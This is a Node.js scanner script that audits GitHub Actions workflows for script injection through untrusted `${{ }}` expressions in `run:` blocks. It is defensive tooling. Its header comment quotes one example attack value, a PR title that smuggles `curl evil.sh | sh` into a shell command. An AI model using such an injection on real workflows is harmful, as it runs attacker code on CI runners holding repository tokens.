#!/usr/bin/env node
/**
 * Workflow injection audit (vant#673)
 *
 * THE GAP: GitHub exposes pull-request controlled values as context variables
 * (`github.event.pull_request.title`, `github.head_ref`, an issue body). A
 * `${{ ... }}` written inside a `run:` block is substituted into the SCRIPT
 * TEXT before the shell parses it, so quoting does not help: a title of
 * `"; curl evil.sh | sh; #` becomes shell syntax on a runner that holds a
 * token. It is the classic "pwn request", and it reads like a debug echo in
 * review.
 *
 * THE RULE: a run block never interpolates an untrusted context. The value
 * goes into `env:` and the script reads the shell variable:
 *
 *   env:
 *     PR_TITLE: ${{ github.event.pull_request.title }}
 *   run: printf '%s\n' "$PR_TITLE"
 *
 * WHAT THIS SCAN DOES: reads every workflow file under
 * `.github/workflows/`, extracts each `run:` block (inline, folded `>` and
 * literal `|` scalars with their real line numbers), and classifies every
 * `${{ ... }}` it finds there.
 *
 *   untrusted  a PR author (or an earlier step) writes the value: github.event.*
 *              except the enumerated fields, github.head_ref, steps/needs
 *              outputs, env.* read as an expression. This FAILS the scan.
 *   review     a collaborator or the repository sets the value (github.base_ref,
 *              github.ref_name, github.sha, dispatch inputs). Printed on every
 *              run, never a failure: the value is not PR-writable text, but env
 *              is still the better route.
 *   safe       a literal, a matrix value from a literal matrix, or an
 *              enumerated server field (github.event_name, github.event.action,
 *              github.event.ref_type).
 *
 * A literal matrix is trusted because the matrix block is part of the workflow
 * source. A matrix built with `fromJSON(...)` or any other expression is not:
 * its values come from data, so its entries are untrusted.
 *
 * Usage:
 *   node scripts/workflow-injection-audit.js                 # scan this tree
 *   node scripts/workflow-injection-audit.js --json          # machine output
 *   node scripts/workflow-injection-audit.js --target <dir>  # scan another tree
 *
 * Exit: 0 when no untrusted interpolation exists, 1 on the first finding (the
 * finding is printed with file:line), 2 on a usage or read error.
 */

'use strict';

const fs = require('fs');
const path = require('path');

// Fields GitHub fills from an enumerated set, not from free text the author
// types. A title, a body, a branch name and a ref are text; these three are not.
const ENUM_EVENT_FIELDS = new Set(['name', 'action', 'ref_type']);

/** Strip the `${{` and `}}` and collapse whitespace, so `github . event` reads. */
function _expr(inner) {
    return String(inner).replace(/\s+/g, ' ').trim();
}

/**
 * Classify one expression found inside a `run:` block.
 * @param {string} inner the text between `${{` and `}}`
 * @param {{matrixLiteral: boolean}} ctx
 * @returns {{level: 'untrusted'|'review'|'safe', why: string}}
 */
function classify(inner, ctx) {
    const e = _expr(inner);
    const untrusted = (why) => ({ level: 'untrusted', why });
    const review = (why) => ({ level: 'review', why });
    const safe = (why) => ({ level: 'safe', why });

    const event = e.match(/^github\.event\.([A-Za-z0-9_]+)/);
    if (event) {
        if (ENUM_EVENT_FIELDS.has(event[1])) {
            return safe('github.event.' + event[1] + ' is an enumerated server value');
        }
        return untrusted('github.event.' + event[1] + ' is PR-writable text');
    }
    if (/^github\.head_ref\b/.test(e)) {
        return untrusted('github.head_ref is the PR branch name');
    }
    if (/^github\.(pull_request|event\.pull_request)\b/.test(e)) {
        return untrusted('a pull_request field is PR-writable text');
    }
    if (/^(steps|needs)\.[A-Za-z0-9_-]+\.outputs\./.test(e)) {
        return untrusted('an earlier step wrote this output: its text is not trusted input');
    }
    if (/^env\./.test(e)) {
        return untrusted('an env expression is still substitution: read $VAR in the script instead');
    }
    if (/^matrix\./.test(e)) {
        return ctx.matrixLiteral
            ? safe('a matrix value from a literal matrix block')
            : untrusted('the matrix is built from data, so its entries are not literals');
    }
    if (/^secrets\./.test(e)) {
        return review('a secret substituted into the script text: pass it through env');
    }
    if (/^github\.(base_ref|ref|ref_name|sha|repository|actor|triggering_actor|workflow|workflow_ref)\b/.test(e)) {
        return review('a repository or collaborator set value: env is still the better route');
    }
    if (/^(inputs|vars|github|needs|steps|matrix|env)\./.test(e)) {
        return review('a value assembled outside the workflow source: env is still the better route');
    }
    return safe('a literal or a server value');
}

/** True when every `matrix:` block in the file is written in the source. */
function _matrixIsLiteral(lines) {
    for (let i = 0; i < lines.length; i++) {
        const m = lines[i].match(/^(\s*)matrix:\s*(.*)$/);
        if (!m) continue;
        const indent = m[1].length;
        const block = [m[2]];
        for (let j = i + 1; j < lines.length; j++) {
            const line = lines[j];
            if (line.trim() === '') continue;
            const ind = line.match(/^\s*/)[0].length;
            if (ind <= indent) break;
            block.push(line);
        }
        if (block.join('\n').includes('${{')) return false;
    }
    return true;
}

/**
 * Every `run:` block in a workflow, with real line numbers.
 * A run key is `run:` at any step indent (inline or `- run:`); a scalar header
 * (`|`, `>`, `|-`, `>-`, `|2`) owns the deeper-indented lines below it, and an
 * inline value owns any deeper-indented continuation (a plain YAML scalar).
 * @returns {Array<{line: number, lines: Array<{line: number, text: string}>}>}
 */
function _runBlocks(lines) {
    const blocks = [];
    for (let i = 0; i < lines.length; i++) {
        const m = lines[i].match(/^(\s*)(?:-\s+)?run:\s*(.*)$/);
        if (!m) continue;
        const indent = m[1].length;
        const rest = m[2].trim();
        const block = [];
        if (/^[|>][+-]?\d*\s*(#.*)?$/.test(rest)) {
            for (let j = i + 1; j < lines.length; j++) {
                if (lines[j].trim() === '') { block.push({ line: j + 1, text: '' }); continue; }
                const ind = lines[j].match(/^\s*/)[0].length;
                if (ind <= indent) break;
                block.push({ line: j + 1, text: lines[j] });
            }
        } else {
            block.push({ line: i + 1, text: rest });
            for (let j = i + 1; j < lines.length; j++) {
                if (lines[j].trim() === '') break;
                const ind = lines[j].match(/^\s*/)[0].length;
                if (ind <= indent) break;
                block.push({ line: j + 1, text: lines[j] });
            }
        }
        blocks.push({ line: i + 1, lines: block });
        i += Math.max(0, block.length - 1);
    }
    return blocks;
}

/** The lines of every run block, flattened, for the expression walk. */
function _runRegions(lines) {
    return _runBlocks(lines).reduce((all, b) => all.concat(b.lines), []);
}

/** Scan one workflow file. */
function scanWorkflow(file) {
    const raw = fs.readFileSync(file, 'utf8');
    const lines = raw.split('\n');
    const ctx = { matrixLiteral: _matrixIsLiteral(lines) };
    const found = [];
    for (const region of _runRegions(lines)) {
        const re = /\$\{\{([\s\S]*?)\}\}/g;
        let m;
        while ((m = re.exec(region.text)) !== null) {
            const expr = _expr(m[1]);
            const verdict = classify(expr, ctx);
            found.push({
                file,
                line: region.line,
                expr: '${{ ' + expr + ' }}',
                level: verdict.level,
                why: verdict.why,
            });
        }
    }
    return found;
}

/** Scan a tree; returns {workflows, runBlocks, refs, findings}. */
function scan(target) {
    const root = path.resolve(target || process.cwd());
    const dir = path.join(root, '.github', 'workflows');
    let names;
    try {
        names = fs.readdirSync(dir).filter((f) => /\.ya?ml$/.test(f)).sort();
    } catch (e) {
        const err = new Error('cannot read ' + dir + ': ' + e.message);
        err.code = 'E_WORKFLOWS_UNREADABLE';
        throw err;
    }
    const findings = [];
    let runBlocks = 0;
    for (const name of names) {
        const file = path.join(dir, name);
        const raw = fs.readFileSync(file, 'utf8');
        runBlocks += _runBlocks(raw.split('\n')).length;
        findings.push(...scanWorkflow(file).map((f) => Object.assign(f, {
            file: path.relative(root, file),
        })));
    }
    const violations = findings.filter((f) => f.level === 'untrusted');
    const review = findings.filter((f) => f.level === 'review');
    return { root, workflows: names.length, runBlocks, findings, violations, review };
}

function _main(argv) {
    const args = argv || process.argv.slice(2);
    const json = args.includes('--json');
    const at = args.indexOf('--target');
    const target = at >= 0 ? args[at + 1] : null;
    if (at >= 0 && !target) {
        console.error('usage: workflow-injection-audit [--json] [--target <dir>]');
        return 2;
    }
    let r;
    try {
        r = scan(target);
    } catch (e) {
        console.error(e.message);
        return 2;
    }

    if (json) {
        console.log(JSON.stringify({
            ok: r.violations.length === 0,
            workflows: r.workflows,
            runBlocks: r.runBlocks,
            violations: r.violations,
            review: r.review,
        }, null, 2));
    } else {
        for (const f of r.violations) {
            console.log('FAIL ' + f.file + ':' + f.line + ': ' + f.expr + ' (' + f.why + ')');
        }
        for (const f of r.review) {
            console.log('note ' + f.file + ':' + f.line + ': ' + f.expr + ' (' + f.why + ')');
        }
        console.log('workflow injection: ' + r.workflows + ' workflow(s), ' + r.runBlocks
            + ' run block(s), ' + r.violations.length + ' untrusted interpolation(s), '
            + r.review.length + ' review note(s)');
    }
    return r.violations.length > 0 ? 1 : 0;
}

module.exports = { scan, scanWorkflow, classify, _runBlocks, _runRegions, _matrixIsLiteral };

if (require.main === module) process.exit(_main());
